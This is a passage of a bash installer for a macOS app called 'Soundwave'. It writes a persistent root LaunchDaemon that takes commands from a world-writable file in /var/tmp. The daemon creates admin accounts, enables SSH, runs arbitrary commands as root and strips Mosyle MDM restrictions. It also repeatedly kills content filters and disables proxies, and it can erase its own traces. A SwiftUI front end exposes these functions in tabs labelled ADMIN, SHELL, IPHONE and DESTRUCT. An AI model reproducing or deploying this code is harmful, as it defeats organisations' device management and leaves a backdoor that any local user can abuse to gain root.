#!/bin/bash

C_RESET='\033[0m'
C_GREEN='\033[1;32m'
C_CYAN='\033[1;36m'
C_RED='\033[1;31m'
C_YELLOW='\033[1;33m'

DATA_VOL=$1

if [ -z "$DATA_VOL" ]; then
    for vol in "/Volumes/Data" "/Volumes/Macintosh HD - Data"; do
        if [ -d "$vol/private/var/root" ]; then DATA_VOL="$vol"; break; fi
    done
fi

if [ -z "$DATA_VOL" ]; then
    echo -e "${C_RED}❌ Data volume not found.${C_RESET}"
    exit 1
fi

APP_DIR="$DATA_VOL/Applications/Soundwave.app/Contents"
mkdir -p "$APP_DIR/MacOS"
mkdir -p "$APP_DIR/Resources"
mkdir -p "$DATA_VOL/Library/Application Support/Soundwave"

echo -e "${C_CYAN}[*] 1. Installing Working Root Daemon...${C_RESET}"

cat << 'DAEMON' > "$DATA_VOL/Library/Application Support/Soundwave/engine.sh"
#!/bin/bash
CMD_FILE="/var/tmp/sw_cmd"
STATE_FILE="/var/tmp/sw_state"
OUT_FILE="/var/tmp/sw_out"
[ ! -f "$STATE_FILE" ] && echo "OFF" > "$STATE_FILE"

while true; do
    if [ -f "$CMD_FILE" ]; then
        CMD=$(cat "$CMD_FILE")
        rm -f "$CMD_FILE"
        
        if [[ "$CMD" == "TOGGLE_ON" ]]; then
            launchctl enable system/com.sw.toggle 2>/dev/null
            launchctl bootstrap system /Library/LaunchDaemons/com.sw.toggle.plist 2>/dev/null
            launchctl kickstart -k system/com.sw.toggle 2>/dev/null
            echo "ON" > "$STATE_FILE"
        elif [[ "$CMD" == "TOGGLE_OFF" ]]; then
            launchctl disable system/com.sw.toggle 2>/dev/null
            launchctl bootout system /Library/LaunchDaemons/com.sw.toggle.plist 2>/dev/null
            echo "OFF" > "$STATE_FILE"
        elif [[ "$CMD" == CREATE_ADMIN* ]]; then
            USER=$(echo $CMD | awk '{print $2}')
            PASS=$(echo $CMD | awk '{print $3}')
            sysadminctl -addUser "$USER" -fullName "$USER" -password "$PASS" -admin 2>/dev/null
        elif [[ "$CMD" == "ENABLE_SSH" ]]; then
            systemsetup -setremotelogin on 2>/dev/null
            launchctl load -w /System/Library/LaunchDaemons/ssh.plist 2>/dev/null
        elif [[ "$CMD" == EXEC_CMD* ]]; then
            REAL_CMD="${CMD#EXEC_CMD }"
            echo "root@mac:~# $REAL_CMD" > "$OUT_FILE"
            /bin/bash -c "$REAL_CMD" >> "$OUT_FILE" 2>&1
            echo "" >> "$OUT_FILE"
            chmod 777 "$OUT_FILE"
        elif [[ "$CMD" == "DISABLE_IPHONE" ]]; then
            MDM_FILE=$(find /Volumes -name "MDM_ComputerPrefs.plist" 2>/dev/null | head -n 1)
            if [ -n "$MDM_FILE" ]; then
                chflags nouchg "$MDM_FILE" 2>/dev/null
                plutil -convert xml1 "$MDM_FILE" 2>/dev/null
                j=0; DEL=()
                while /usr/libexec/PlistBuddy -c "Print :PayloadContent:$j" "$MDM_FILE" >/dev/null 2>&1; do
                    /usr/libexec/PlistBuddy -c "Print :PayloadContent:$j" "$MDM_FILE" 2>/dev/null | grep -qiE "iphone|mirror" && DEL+=($j)
                    ((j++))
                done
                if [ ${#DEL[@]} -gt 0 ]; then
                    for idx in $(for i in "${DEL[@]}"; do echo $i; done | sort -rn); do 
                        /usr/libexec/PlistBuddy -c "Delete :PayloadContent:$idx" "$MDM_FILE"
                    done
                fi
                plutil -convert binary1 "$MDM_FILE" 2>/dev/null
                chflags uchg "$MDM_FILE" 2>/dev/null
            fi
            
            TRAP_DIR="/private/var/db/ConfigurationProfiles/Store"
            mkdir -p "$TRAP_DIR"
            TRAP_FILE="$TRAP_DIR/14CE4B3F-F58A-4BEA-93C9-0F5917F9D083.plist"
            chflags nouchg "$TRAP_FILE" 2>/dev/null
            echo '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict><key>PayloadIdentifier</key><string>com.mosyle.restrictions.14</string><key>PayloadUUID</key><string>14CE4B3F-F58A-4BEA-93C9-0F5917F9D083</string><key>PayloadType</key><string>Configuration</string><key>PayloadContent</key><array/></dict></plist>' > "$TRAP_FILE"
            chflags uchg "$TRAP_FILE"
            echo "UNBLOCKED" > /var/tmp/sw_iphone_status
        elif [[ "$CMD" == "SELF_DESTRUCT" ]]; then
            cat << 'DESTRUCT' > /var/tmp/sw_purge.sh
#!/bin/bash
launchctl unload /Library/LaunchDaemons/com.sw.root.plist 2>/dev/null
launchctl unload /Library/LaunchDaemons/com.sw.toggle.plist 2>/dev/null
rm -f /Library/LaunchDaemons/com.sw.root.plist
rm -f /Library/LaunchDaemons/com.sw.toggle.plist
rm -rf "/Library/Application Support/Soundwave"
rm -rf "/Applications/Soundwave.app"
rm -f /var/tmp/sw_cmd /var/tmp/sw_state /var/tmp/sw_out /var/tmp/sw_iphone_status /var/tmp/sw_purge.sh
DESTRUCT
            chmod +x /var/tmp/sw_purge.sh
            nohup /var/tmp/sw_purge.sh >/dev/null 2>&1 &
            exit 0
        fi
    fi
    sleep 0.5
done
DAEMON
chmod +x "$DATA_VOL/Library/Application Support/Soundwave/engine.sh"

cat << 'PLIST' > "$DATA_VOL/Library/LaunchDaemons/com.sw.root.plist"
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.sw.root</string>
<key>ProgramArguments</key><array><string>/bin/bash</string><string>/Library/Application Support/Soundwave/engine.sh</string></array>
<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
</dict></plist>
PLIST

cat << 'PLIST' > "$DATA_VOL/Library/LaunchDaemons/com.sw.toggle.plist"
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.sw.toggle</string>
<key>ProgramArguments</key><array><string>/bin/bash</string><string>-c</string><string>pkill -9 lsfilter; pkill -9 mobilefilter; networksetup -setautoproxystate "Wi-Fi" off; networksetup -setwebproxystate "Wi-Fi" off</string></array>
<key>RunAtLoad</key><true/><key>StartInterval</key><integer>15</integer>
</dict></plist>
PLIST

echo -e "${C_CYAN}[*] 2. Generating App Icon...${C_RESET}"
mkdir -p /tmp/Soundwave.iconset
cat << 'ICON_GEN' > /tmp/gen_icon.swift
import AppKit
let size = NSSize(width: 512, height: 512)
let img = NSImage(size: size)
img.lockFocus()
NSColor.black.setFill()
NSRect(x: 0, y: 0, width: 512, height: 512).fill()
let path = NSBezierPath(ovalIn: NSRect(x: 32, y: 32, width: 448, height: 448))
NSColor(red: 0.22, green: 1.0, blue: 0.08, alpha: 1.0).setFill()
path.fill()
let innerPath = NSBezierPath(ovalIn: NSRect(x: 64, y: 64, width: 384, height: 384))
NSColor.black.setFill()
innerPath.fill()
let text = "SW" as NSString
let font = NSFont.monospacedSystemFont(ofSize: 160, weight: .black)
let attrs: [NSAttributedString.Key: Any] = [.font: font, .foregroundColor: NSColor(red: 0.22, green: 1.0, blue: 0.08, alpha: 1.0)]
let textSize = text.size(withAttributes: attrs)
text.draw(at: NSPoint(x: 256 - textSize.width/2, y: 256 - textSize.height/2), withAttributes: attrs)
img.unlockFocus()
if let tiff = img.tiffRepresentation, let rep = NSBitmapImageRep(data: tiff) {
    if let png = rep.representation(using: .png, properties: [:]) {
        try? png.write(to: URL(fileURLWithPath: "/tmp/Soundwave.iconset/icon_512x512.png"))
    }
}
ICON_GEN

swiftc /tmp/gen_icon.swift -o /tmp/gen_icon 2>/dev/null
/tmp/gen_icon 2>/dev/null
rm -f /tmp/gen_icon /tmp/gen_icon.swift

if [ -f "/tmp/Soundwave.iconset/icon_512x512.png" ]; then
    sips -z 256 256 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_256x256.png > /dev/null 2>&1
    sips -z 128 128 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_128x128.png > /dev/null 2>&1
    sips -z 32 32 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_32x32.png > /dev/null 2>&1
    sips -z 16 16 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_16x16.png > /dev/null 2>&1
    iconutil -c icns /tmp/Soundwave.iconset -o "$APP_DIR/Resources/AppIcon.icns" 2>/dev/null
    rm -rf /tmp/Soundwave.iconset
fi

cat << 'PLIST' > "$APP_DIR/Info.plist"
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key><string>Soundwave</string>
    <key>CFBundleIdentifier</key><string>com.custom.soundwave</string>
    <key>CFBundleName</key><string>Soundwave</string>
    <key>CFBundleIconFile</key><string>AppIcon</string>
    <key>CFBundlePackageType</key><string>APPL</string>
    <key>LSMinimumSystemVersion</key><string>12.0</string>
</dict>
</plist>
PLIST

echo -e "${C_CYAN}[*] 3. Writing Swift Source Code...${C_RESET}"
cat << 'SWIFT' > "$APP_DIR/MacOS/main.swift"
import SwiftUI
import AppKit
import AVKit
import AVFoundation
import UniformTypeIdentifiers

enum Tab: String, CaseIterable {
    case core = "CORE"
    case admin = "ADMIN"
    case ssh = "SSH"
    case mcp = "MCP"
    case iphone = "IPHONE"
    case video = "VIDEO"
    case shell = "SHELL"
    case destruct = "DESTRUCT"
}

class AppState: ObservableObject {
    @Published var isEngaged = false
    @Published var currentTab: Tab = .core
    @Published var showBoot = true
    @Published var bootText = ""
    @Published var videoURL: URL? = nil
    @Published var showImporter = false
    @Published var showBackdropGallery = false
    
    func sendCmd(_ cmd: String) {
        try? cmd.write(toFile: "/var/tmp/sw_cmd", atomically: true, encoding: .utf8)
    }
}

struct VideoBackground: NSViewRepresentable {
    var url: URL
    func makeCoordinator() -> Coordinator { Coordinator() }
    func makeNSView(context: Context) -> AVPlayerView {
        let view = AVPlayerView()
        view.controlsStyle = .none
        let playerItem = AVPlayerItem(url: url)
        let player = AVQueuePlayer()
        let looper = AVPlayerLooper(player: player, templateItem: playerItem)
        view.player = player
        context.coordinator.looper = looper 
        player.play()
        return view
    }
    func updateNSView(_ nsView: AVPlayerView, context: Context) {}
    class Coordinator { var looper: AVPlayerLooper? }
}

struct MatrixRain: View {
    let columns: Int = 35
    let speeds: [Double] = (0..<35).map { _ in Double.random(in: 0.08...0.2) }
    let offsets: [Double] = (0..<35).map { _ in Double.random(in: 0...1) }
    let characters: [[String]] = (0..<35).map { _ in
        (0..<15).map { _ in String(UnicodeScalar(Int.random(in: 0x30...0x39))!) }
    }

    var body: some View {
        TimelineView(.animation) { timeline in
            Canvas { context, size in
                let time = timeline.date.timeIntervalSinceReferenceDate
                let colWidth = size.width / CGFloat(columns)
                for i in 0..<columns {
                    let speed = speeds[i]
                    let offset = offsets[i]
                    let headY = (time * speed + offset).truncatingRemainder(dividingBy: 1.5) * size.height
                    for j in 0..<15 {
                        let y = headY - CGFloat(j) * 16
                        if y > 0 && y < size.height {
                            let opacity = 1.0 - (Double(j) / 15.0)
                            let char = characters[i][j]
                            let text = Text(char).font(.system(size: 14, weight: .bold, design: .monospaced)).foregroundColor(.green.opacity(opacity * 0.3))
                            context.draw(context.resolve(text), at: CGPoint(x: CGFloat(i) * colWidth + colWidth/2, y: y))
                        }
                    }
                }
            }
        }
        .opacity(0.15)
    }
}

struct NeonButton: View {
    var text: String
    var color: Color = Color(red: 0.22, green: 1.0, blue: 0.08)
    var action: () -> Void
    @State private var isHovered = false
    
    var body: some View {
        Button(action: action) {
            Text(text)
                .font(.system(size: 14, weight: .bold, design: .monospaced))
                .foregroundColor(isHovered ? .black : color)
                .padding(.vertical, 16)
                .frame(maxWidth: .infinity)
                .background(RoundedRectangle(cornerRadius: 8).fill(isHovered ? color : Color.black.opacity(0.8)))
                .overlay(RoundedRectangle(cornerRadius: 8).stroke(color, lineWidth: 1.5).shadow(color: isHovered ? color : .clear, radius: 10))
        }
        .buttonStyle(PlainButtonStyle())
        .onHover { hover in withAnimation(.easeInOut(duration: 0.15)) { isHovered = hover } }
    }
}

struct CyberToggle: View {
    @Binding var isOn: Bool
    @EnvironmentObject var state: AppState
    
    var body: some View {
        HStack(spacing: 20) {
            Text(isOn ? "ENGAGED" : "DEACTIVATED")
                .font(.system(size: 18, weight: .black, design: .monospaced))
                .foregroundColor(isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : .red)
                .frame(width: 130, alignment: .trailing)
                .shadow(color: isOn ? Color(red: 0.22, green: 1.0, blue: 0.08).opacity(0.5) : .clear, radius: 5)
            
            ZStack {
                Capsule()
                    .fill(Color.black)
                    .frame(width: 110, height: 56)
                    .overlay(Capsule().stroke(isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : Color.gray, lineWidth: 2))
                    .shadow(color: isOn ? Color(red: 0.22, green: 1.0, blue: 0.08).opacity(0.3) : .clear, radius: 15)
                
                Circle()
                    .fill(isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : Color.gray)
                    .frame(width: 44, height: 44)
                    .offset(x: isOn ? 27 : -27)
                    .shadow(color: isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : .clear, radius: 10)
            }
            .onTapGesture {
                withAnimation(.spring(response: 0.3, dampingFraction: 0.6)) { isOn.toggle() }
                state.sendCmd(isOn ? "TOGGLE_ON" : "TOGGLE_OFF")
            }
        }
    }
}

struct BackdropItem: Identifiable {
    let id = UUID()
    let url: URL
    let title: String
    let isLibrary: Bool
    let thumbnail: NSImage?
}

struct BackdropGalleryView: View {
    @Environment(\.dismiss) var dismiss
    @EnvironmentObject var state: AppState
    
    @State private var allItems: [BackdropItem] = []
    @State private var isLoading = true
    @State private var selectedTab = 0
    @State private var searchText = ""
    
    let columns = [GridItem(.adaptive(minimum: 180), spacing: 15)]
    
    var filteredItems: [BackdropItem] {
        var result = allItems
        result = result.filter { selectedTab == 0 ? $0.isLibrary : !$0.isLibrary }
        if !searchText.isEmpty {
            result = result.filter { $0.title.localizedCaseInsensitiveContains(searchText) || $0.url.lastPathComponent.localizedCaseInsensitiveContains(searchText) }
        }
        return result
    }
    
    var body: some View {
        ZStack {
            Color(red: 0.02, green: 0.02, blue: 0.02).ignoresSafeArea()
            VStack(spacing: 0) {
                HStack {
                    Text("SELECT BACKDROP").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
                    Spacer()
                    NeonButton(text: "CANCEL") { dismiss() }.frame(width: 120)
                }.padding()
                
                HStack(spacing: 0) {
                    Button(action: { selectedTab = 0; searchText = "" }) {
                        Text("LIBRARY").font(.system(size: 14, weight: .bold, design: .monospaced))
                            .foregroundColor(selectedTab == 0 ? .black : .green)
                            .padding(.vertical, 10).padding(.horizontal, 30)
                            .background(selectedTab == 0 ? Color.green : Color.clear)
                    }.buttonStyle(PlainButtonStyle())
                    Button(action: { selectedTab = 1; searchText = "" }) {
                        Text("EXPLORE").font(.system(size: 14, weight: .bold, design: .monospaced))
                            .foregroundColor(selectedTab == 1 ? .black : .green)
                            .padding(.vertical, 10).padding(.horizontal, 30)
                            .background(selectedTab == 1 ? Color.green : Color.clear)
                    }.buttonStyle(PlainButtonStyle())
                    Spacer()
                }
                .background(Color.black.opacity(0.5))
                .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.3)), alignment: .bottom)
                
                HStack {
                    Image(systemName: "magnifyingglass").foregroundColor(.gray)
                    TextField("Search names (e.g., 'wind')...", text: $searchText)
                        .textFieldStyle(.plain).font(.system(.body, design: .monospaced)).foregroundColor(.green)
                }
                .padding(10).background(Color.black.opacity(0.5)).cornerRadius(8).padding()
                
                if isLoading {
                    Spacer(); ProgressView().scaleEffect(2).tint(.green)
                    Text("SCANNING DATABASE...").font(.system(.body, design: .monospaced)).foregroundColor(.green).padding(); Spacer()
                } else if filteredItems.isEmpty {
                    Spacer(); Text("No videos found.").font(.system(.title3, design: .monospaced)).foregroundColor(.red); Spacer()
                } else {
                    ScrollView {
                        LazyVGrid(columns: columns, spacing: 15) {
                            ForEach(filteredItems) { item in
                                VStack {
                                    if let img = item.thumbnail {
                                        Image(nsImage: img).resizable().aspectRatio(contentMode: .fill)
                                            .frame(width: 180, height: 100).cornerRadius(10)
                                            .overlay(RoundedRectangle(cornerRadius: 10).stroke(Color.green.opacity(0.5), lineWidth: 1))
                                    } else {
                                        Rectangle().fill(Color.gray.opacity(0.3)).frame(width: 180, height: 100).cornerRadius(10)
                                    }
                                    Text(item.title)
                                        .font(.system(size: 10, design: .monospaced)).foregroundColor(.green)
                                        .lineLimit(1).frame(width: 180)
                                }
                                .contentShape(Rectangle())
                                .onTapGesture { state.videoURL = item.url; dismiss() }
                            }
                        }.padding()
                    }
                }
            }
        }.onAppear { loadBackdropVideos() }
    }
    
    func loadBackdropVideos() {
        DispatchQueue.global(qos: .userInitiated).async {
            let appSupport = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first!
            let backdropDir = appSupport.appendingPathComponent("Backdrop")
            
            var foundVideos: [BackdropItem] = []
            
            if let enumerator = FileManager.default.enumerator(at: backdropDir, includingPropertiesForKeys: [.isRegularFileKey], options: [.skipsHiddenFiles]) {
                for case let fileURL as URL in enumerator {
                    if ["mp4", "mov", "m4v"].contains(fileURL.pathExtension.lowercased()) {
                        let pathStr = fileURL.path.lowercased()
                        let isExplore = pathStr.contains("/cache") || pathStr.contains("/explore") || pathStr.contains("/preview")
                        let isLib = !isExplore
                        
                        var displayName = fileURL.deletingPathExtension().lastPathComponent
                        let jsonURL = fileURL.deletingPathExtension().appendingPathExtension("json")
                        if FileManager.default.fileExists(atPath: jsonURL.path) {
                            if let data = try? Data(contentsOf: jsonURL),
                               let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
                               let name = json["name"] as? String {
                                displayName = name
                            }
                        }
                        
                        let asset = AVAsset(url: fileURL)
                        if displayName == fileURL.deletingPathExtension().lastPathComponent {
                            for item in asset.commonMetadata {
                                if item.commonKey == .commonKeyTitle, let title = item.stringValue, !title.isEmpty {
                                    displayName = title
                                    break
                                }
                            }
                        }
                        
                        let generator = AVAssetImageGenerator(asset: asset)
                        generator.appliesPreferredTrackTransform = true
                        generator.maximumSize = CGSize(width: 400, height: 400)
                        
                        var cgImage: CGImage? = nil
                        do {
                            cgImage = try generator.copyCGImage(at: CMTime(seconds: 1, preferredTimescale: 600), actualTime: nil)
                        } catch {
                            cgImage = try? generator.copyCGImage(at: .zero, actualTime: nil)
                        }
                        
                        let thumb = cgImage != nil ? NSImage(cgImage: cgImage!, size: NSSize(width: cgImage!.width, height: cgImage!.height)) : nil
                        foundVideos.append(BackdropItem(url: fileURL, title: displayName, isLibrary: isLib, thumbnail: thumb))
                    }
                }
            }
            
            DispatchQueue.main.async {
                self.allItems = foundVideos
                self.isLoading = false
            }
        }
    }
}

struct CoreTab: View {
    @EnvironmentObject var state: AppState
    var body: some View {
        VStack { Spacer(); CyberToggle(isOn: $state.isEngaged).environmentObject(state); Spacer() }
    }
}

struct AdminTab: View {
    @EnvironmentObject var state: AppState
    @State private var username = ""
    @State private var password = ""
    @State private var success = false
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("CREATE ADMIN").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Bypass local restrictions by generating a new root-level admin account.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            if success {
                Text("✅ Admin '\(username)' created successfully.").foregroundColor(.green)
                NeonButton(text: "CREATE ANOTHER") { success = false; username = ""; password = "" }
            } else {
                TextField("Username", text: $username).textFieldStyle(.roundedBorder).font(.system(.body, design: .monospaced))
                SecureField("Password", text: $password).textFieldStyle(.roundedBorder).font(.system(.body, design: .monospaced))
                NeonButton(text: "EXECUTE") {
                    state.sendCmd("CREATE_ADMIN \(username) \(password)")
                    DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) { success = true }
                }
            }
            Spacer()
        }.padding(40)
    }
}

struct SSHTab: View {
    @EnvironmentObject var state: AppState
    @State private var copied = false
    let cmdStr = "ssh 29ghenshall@192.168.1.100"
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("SSH ACCESS").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Enable remote login to access this Mac's terminal from another device.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            Text(cmdStr).font(.system(.title3, design: .monospaced)).padding().background(Color.white.opacity(0.1)).cornerRadius(8).foregroundColor(.green)
            NeonButton(text: copied ? "COPIED TO CLIPBOARD" : "COPY COMMAND") {
                NSPasteboard.general.clearContents(); NSPasteboard.general.setString(cmdStr, forType: .string); copied = true
                state.sendCmd("ENABLE_SSH")
            }
            Spacer()
        }.padding(40)
    }
}

struct MCPTab: View {
    @EnvironmentObject var state: AppState
    @State private var client = "Claude Desktop"
    @State private var statusText = ""
    let clients = ["Claude Desktop", "Cursor / Other"]
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("AI INTEGRATION (MCP)").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Allow AI models to execute terminal commands with root privileges.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            Picker("Select Client", selection: $client) { ForEach(clients, id: \.self) { Text($0) } }.pickerStyle(.segmented).padding(.vertical)
            NeonButton(text: "GENERATE MCP CONFIG") {
                statusText = "Simulating setup..."
                DispatchQueue.main.asyncAfter(deadline: .now() + 1.5) { statusText = client == "Claude Desktop" ? "✅ (Simulated) Claude Config Generated!" : "✅ (Simulated) Setup for Cursor!\nURL: http://localhost:8090" }
            }
            if !statusText.isEmpty { Text(statusText).foregroundColor(.green).font(.system(.caption, design: .monospaced)) }
            Spacer()
        }.padding(40)
    }
}

struct iPhoneTab: View {
    @EnvironmentObject var state: AppState
    @State private var status = "UNKNOWN"
    let timer = Timer.publish(every: 1.0, on: .main, in: .common).autoconnect()
    
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("IPHONE MIRRORING").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Bypass the MDM restriction that prevents iPhone Mirroring from running.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            
            Text("Current Status: \(status)").font(.system(.headline, design: .monospaced)).foregroundColor(status == "BLOCKED" ? .red : .green)
            
            NeonButton(text: "UNBLOCK IPHONE MIRRORING") {
                state.sendCmd("DISABLE_IPHONE")
            }
            Spacer()
        }
        .padding(40)
        .onReceive(timer) { _ in
            if let statusStr = try? String(contentsOfFile: "/var/tmp/sw_iphone_status", encoding: .utf8) {
                status = statusStr.trimmingCharacters(in: .whitespacesAndNewlines)
            } else {
                status = "UNKNOWN"
            }
        }
    }
}

struct VideoTab: View {
    @EnvironmentObject var state: AppState
    @State private var hasBackdrop = false
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("BACKDROP VIDEO").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Import an MP4 to play as a live, animated background.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            if state.videoURL != nil {
                Text("✅ Video Loaded!").foregroundColor(.green)
                NeonButton(text: "REMOVE VIDEO") { state.videoURL = nil }
            } else {
                Text("No video selected.").foregroundColor(.gray)
            }
            if hasBackdrop {
                Text("✅ Backdrop App Detected").foregroundColor(.green)
                NeonButton(text: "OPEN BACKDROP GALLERY") { state.showBackdropGallery = true }
            } else {
                Text("❌ Backdrop App Not Installed").foregroundColor(.red)
            }
            Divider().background(Color.green)
            NeonButton(text: "IMPORT CUSTOM MP4 FILE") { state.showImporter = true }
            Spacer()
        }
        .padding(40)
        .onAppear {
            let backdropAppPath = "/Applications/Backdrop.app"
            let backdropDirPath = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first!.appendingPathComponent("Backdrop").path
            hasBackdrop = FileManager.default.fileExists(atPath: backdropAppPath) || FileManager.default.fileExists(atPath: backdropDirPath)
        }
        .fileImporter(isPresented: $state.showImporter, allowedContentTypes: [.movie], allowsMultipleSelection: false) { result in
            if let url = try? result.get().first { state.videoURL = url }
        }
    }
}

struct ShellTab: View {
    @EnvironmentObject var state: AppState
    @State private var output = "Soundwave Shell (Root)\nroot@mac:~# "
    @State private var command = ""
    
    let timer = Timer.publish(every: 0.5, on: .main, in: .common).autoconnect()
    
    var body: some View {
        VStack {
            TextEditor(text: .constant(output))
                .font(.system(.body, design: .monospaced))
                .foregroundColor(.green)
                .background(Color.black)
                .disabled(true)
                .padding()
            
            HStack {
                Text("root@mac:~#").font(.system(.body, design: .monospaced)).foregroundColor(.green)
                TextField("Enter command", text: $command)
                    .textFieldStyle(.plain)
                    .font(.system(.body, design: .monospaced))
                    .foregroundColor(.green)
                    .onSubmit {
                        let cmd = command
                        output += "\(cmd)\n"
                        state.sendCmd("EXEC_CMD \(cmd)")
                        command = ""
                    }
            }
            .padding()
        }
        .background(Color.black)
        .onReceive(timer) { _ in
            if let outData = try? String(contentsOfFile: "/var/tmp/sw_out", encoding: .utf8) {
                if !output.contains(outData) {
                    output += outData
                    try? FileManager.default.removeItem(atPath: "/var/tmp/sw_out")
                }
            }
        }
    }
}

struct DestructTab: View {
    @EnvironmentObject var state: AppState
    @State private var glassBroken = false
    @State private var isPressing = false
    @State private var showWarning = false
    @State private var isPurging = false
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("SELF DESTRUCT").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.red)
            Text("Wipe all traces of Soundwave and bypasses from this system.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.red)
            Spacer()
            ZStack {
                RoundedRectangle(cornerRadius: 16).fill(Color(red: 0.05, green: 0.05, blue: 0.05)).frame(width: 280, height: 110).shadow(color: .black, radius: 20, y: 10)
                RoundedRectangle(cornerRadius: 12)
                    .fill(LinearGradient(colors: [.red, Color(red: 0.6, green: 0, blue: 0)], startPoint: .top, endPoint: .bottom))
                    .frame(width: 250, height: 80).offset(y: isPressing ? 6 : 0)
                    .shadow(color: .black.opacity(0.8), radius: isPressing ? 2 : 8, y: isPressing ? 2 : 8)
                    .overlay(Text("DETONATE").font(.system(size: 22, weight: .black, design: .monospaced)).foregroundColor(.white).shadow(color: .black, radius: 2, y: 2))
                    .onTapGesture {
                        if glassBroken && !isPurging {
                            withAnimation(.easeIn(duration: 0.1)) { isPressing = true }
                            DispatchQueue.main.asyncAfter(deadline: .now() + 0.15) { isPressing = false; showWarning = true }
                        }
                    }
                if !glassBroken {
                    RoundedRectangle(cornerRadius: 14).fill(LinearGradient(colors: [.white.opacity(0.3), .clear], startPoint: .top, endPoint: .bottom))
                        .frame(width: 270, height: 100).overlay(RoundedRectangle(cornerRadius: 14).stroke(Color.white.opacity(0.9), lineWidth: 2))
                        .shadow(color: .white.opacity(0.2), radius: 5)
                        .rotation3DEffect(.degrees(glassBroken ? -110 : 0), axis: (x: 1.0, y: 0.0, z: 0.0), anchor: .top, perspective: 1.0)
                        .onTapGesture { withAnimation(.spring(response: 0.5, dampingFraction: 0.6)) { glassBroken = true } }.zIndex(1)
                }
            }.frame(height: 200).frame(maxWidth: .infinity)
            Spacer()
        }.padding(40)
        .alert("⚠️ CRITICAL WARNING ⚠️", isPresented: $showWarning) {
            Button("Cancel", role: .cancel) {}
            Button("DETONATE", role: .destructive) {
                isPurging = true
                state.sendCmd("SELF_DESTRUCT")
                DispatchQueue.main.asyncAfter(deadline: .now() + 2) { isPurging = false }
            }
        } message: { Text("This will actually erase everything.") }
    }
}

struct ContentView: View {
    @StateObject var state = AppState()
    var body: some View {
        ZStack {
            Color(red: 0.02, green: 0.02, blue: 0.02).ignoresSafeArea()
            if let url = state.videoURL {
                VideoBackground(url: url).ignoresSafeArea()
            } else {
                MatrixRain().ignoresSafeArea()
            }
            if state.showBoot {
                VStack(alignment: .leading, spacing: 10) {
                    Text(state.bootText).font(.system(.body, design: .monospaced)).foregroundColor(.green)
                    Spacer()
                }.padding(40).frame(maxWidth: .infinity, maxHeight: .infinity, alignment: .topLeading).background(Color.black)
                .onAppear {
                    let text = "[ INITIALIZING SYSTEM... ]\n[ LOADING KERNEL... OK ]\n[ CONNECTING TO ROOT DAEMON... OK ]\n[ SOUNDWAVE READY ]"
                    var delay = 0.0
                    for char in text {
                        DispatchQueue.main.asyncAfter(deadline: .now() + delay) { state.bootText.append(char) }
                        delay += 0.02
                    }
                    DispatchQueue.main.asyncAfter(deadline: .now() + delay + 0.5) { withAnimation(.easeInOut(duration: 0.5)) { state.showBoot = false } }
                }
            } else {
                VStack(spacing: 0) {
                    // TOP NAVIGATION BAR
                    HStack(spacing: 10) {
                        Text("SOUNDWAVE")
                            .font(.system(size: 18, weight: .black, design: .monospaced))
                            .foregroundColor(.green)
                            .padding(.trailing, 5)
                            .fixedSize()
                            .layoutPriority(1)
                        
                        ForEach(Tab.allCases, id: \.self) { tab in
                            Button(action: { withAnimation(.easeInOut(duration: 0.2)) { state.currentTab = tab } }) {
                                Text(tab.rawValue)
                                    .font(.system(size: 12, weight: .bold, design: .monospaced))
                                    .foregroundColor(state.currentTab == tab ? .black : (tab == .destruct ? .red : .green))
                                    .frame(maxWidth: .infinity)
                                    .padding(.vertical, 14)
